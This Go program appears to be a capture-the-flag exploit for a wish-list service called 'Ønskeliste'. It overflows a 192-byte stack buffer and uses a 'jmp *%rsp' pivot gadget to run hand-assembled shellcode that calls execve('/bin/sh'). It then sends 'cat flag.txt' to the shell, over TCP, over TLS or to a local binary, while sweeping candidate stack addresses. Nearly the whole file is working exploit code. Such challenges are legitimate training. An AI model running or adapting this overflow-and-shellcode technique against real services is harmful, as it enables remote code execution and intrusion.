// Command onskel exploits the Ønskeliste wish-list service.
//
// read_wish() does read(0, buf, 216) into a 192-byte buffer at rbp-0xc0, so the
// write reaches the saved rbp and the return address. Two memsets then clear
// buf[18..144) and buf[160..192), leaving buf[0..18) and buf[144..160) live.
//
// wishlist_pivot() is "push rbp; mov rbp,rsp; jmp *%rsp", and jmp *%rsp jumps to
// the value in rsp, so after ret pops the pivot rsp sits on the return-address
// slot and execution starts there: a 16-byte entry at buf+200. That entry jumps
// back to the head, which lands in the zeroed gap. The gap runs as
// "add [rax],al", so the head points rax at the memset-cleared area.
//
// Usage: onskel [--tls] [-start addr] [-end addr] [-step n] <host> <port>
package main

import (
	"bufio"
	"crypto/tls"
	"flag"
	"fmt"
	"io"
	"net"
	"os"
	"os/exec"
	"strings"
	"time"
)

const (
	pivot      = 0x401166 // push rbp; mov rbp,rsp; jmp *%rsp
	bufSize    = 216
	headLen    = 18  // buf[0..18) survives the memsets
	tailAt     = 144 // buf[144..160) survives the memsets
	entryAt    = 200 // jmp *%rsp starts execution here
	stringAt   = 208 // "/bin/sh\0" rides in the padding slot
	scratchAt  = 160 // the gap's "add [rax],al" target, cleared by memset
	retAt      = 200
	savedRbpAt = 192
)

// head sets the execve arguments, then falls into the zeroed gap.
// lea rdi/rax use rip-relative offsets, so they are written for the buffer
// start: lea rdi points at stringAt and lea rax at scratchAt.
var head = []byte{
	0x31, 0xf6, // xor esi, esi        (argv = NULL)
	0x31, 0xd2, // xor edx, edx        (envp = NULL)
	0x48, 0x8d, 0x05, 0x95, 0x00, 0x00, 0x00, // lea rax, [rip+149] -> buf+160
	0x48, 0x8d, 0x3d, 0xbe, 0x00, 0x00, 0x00, // lea rdi, [rip+190] -> buf+208 "/bin/sh"
}

// tail runs the syscall once the gap has been walked.
var tail = []byte{
	0x31, 0xc0, // xor eax, eax
	0xb0, 0x3b, // mov al, 59  (SYS_execve)
	0x0f, 0x05, // syscall
}

// entry sits in the return-address slot: a short jump back to the head, padded
// with nops; buf+208 then holds the "/bin/sh" string the head points rdi at.
var entry = []byte{
	0xe9, 0x33, 0xff, 0xff, 0xff, // jmp  -> buf+0 (head)
	0x90, 0x90, 0x90, // padding to buf+208
}

func payload(bufAddr uint64) []byte {
	p := make([]byte, bufSize)
	for i := range p {
		p[i] = 0x90
	}
	copy(p[0:headLen], head)
	copy(p[tailAt:], tail)
	// ret loads this qword into rbp, the pivot pushes it back onto the stack at
	// buf+200, and jmp *%rsp starts executing there, so this is the entry.
	copy(p[savedRbpAt:], entry)
	copy(p[stringAt:], "/bin/sh\x00")
	put64(p[retAt:], pivot) // ret -> wishlist_pivot
	return p
}

func put64(b []byte, v uint64) {
	for i := 0; i < 8; i++ {
		b[i] = byte(v >> (8 * i))
	}
}

func main() {
	var (
		useTLS = flag.Bool("tls", false, "wrap the connection in TLS")
		local  = flag.String("exec", "", "run this binary with the payload on stdin instead of using the network")
		start  = flag.Uint64("start", 0x7ffffffdd000, "first stack address to try")
		end    = flag.Uint64("end", 0x7fffffffec00, "last stack address to try (inclusive)")
		step   = flag.Uint64("step", 16, "stack address step")
	)
	flag.Parse()
	args := flag.Args()
	if len(args) < 2 && *local == "" {
		fmt.Fprintln(os.Stderr, "usage: onskel [--tls] [-start addr] [-end addr] [-step n] <host> <port>")
		fmt.Fprintln(os.Stderr, "       onskel -exec ./onskeliste [-start addr] [-end addr] [-step n]")
		os.Exit(1)
	}
	host, port := "", ""
	if len(args) >= 2 {
		host, port = args[0], args[1]
	}
	for a := *start; a <= *end; a += *step {
		var (
			out string
			ok  bool
		)
		if *local != "" {
			out, ok = tryLocal(*local, a)
		} else {
			out, ok = try(host, port, a, *useTLS)
		}
		if !ok {
			fmt.Fprintf(os.Stderr, "miss 0x%x\n", a)
			continue
		}
		fmt.Printf("stack=0x%x\n%s\n", a, out)
		return
	}
	os.Exit(1)
}

// tryLocal runs the challenge binary with the payload and the follow-up command
// on stdin, which mirrors how the remote service feeds read(2).
func tryLocal(path string, bufAddr uint64) (string, bool) {
	cmd := exec.Command(path)
	in, err := cmd.StdinPipe()
	if err != nil {
		fmt.Fprintln(os.Stderr, "stdin:", err)
		return "", false
	}
	out, err := cmd.StdoutPipe()
	if err != nil {
		fmt.Fprintln(os.Stderr, "stdout:", err)
		return "", false
	}
	cmd.Stderr = io.Discard
	if err := cmd.Start(); err != nil {
		fmt.Fprintln(os.Stderr, "start:", err)
		return "", false
	}
	_, _ = in.Write(append(payload(bufAddr), "cat flag.txt\n"...))
	_ = in.Close()

	data, _ := io.ReadAll(out)
	_ = cmd.Wait()
	return flagFrom(data)
}

func try(host, port string, bufAddr uint64, useTLS bool) (string, bool) {
	conn, err := dial(host, port, useTLS)
	if err != nil {
		fmt.Fprintln(os.Stderr, "dial:", err)
		return "", false
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(5 * time.Second))

	r := bufio.NewReader(conn)
	_, _ = r.ReadString('\n') // banner
	_, _ = r.ReadString('\n') // prompt

	// One write: read() takes the first 216 bytes, and the leftover line is
	// already queued on stdin when the shell starts.
	buf := append(payload(bufAddr), "cat flag.txt\n"...)
	if _, err := conn.Write(buf); err != nil {
		fmt.Fprintln(os.Stderr, "write:", err)
		return "", false
	}

	out, _ := io.ReadAll(r)
	return flagFrom(out)
}

func flagFrom(data []byte) (string, bool) {
	s := string(data)
	i := strings.Index(s, "NC3{")
	if i < 0 {
		return "", false
	}
	j := strings.Index(s[i:], "}")
	if j < 0 {
		return "", false
	}
	return s[i : i+j+1], true
}

func dial(host, port string, useTLS bool) (net.Conn, error) {
	addr := host + ":" + port
	if useTLS {
		return tls.Dial("tcp", addr, &tls.Config{InsecureSkipVerify: true})
	}
	return net.Dial("tcp", addr)
}
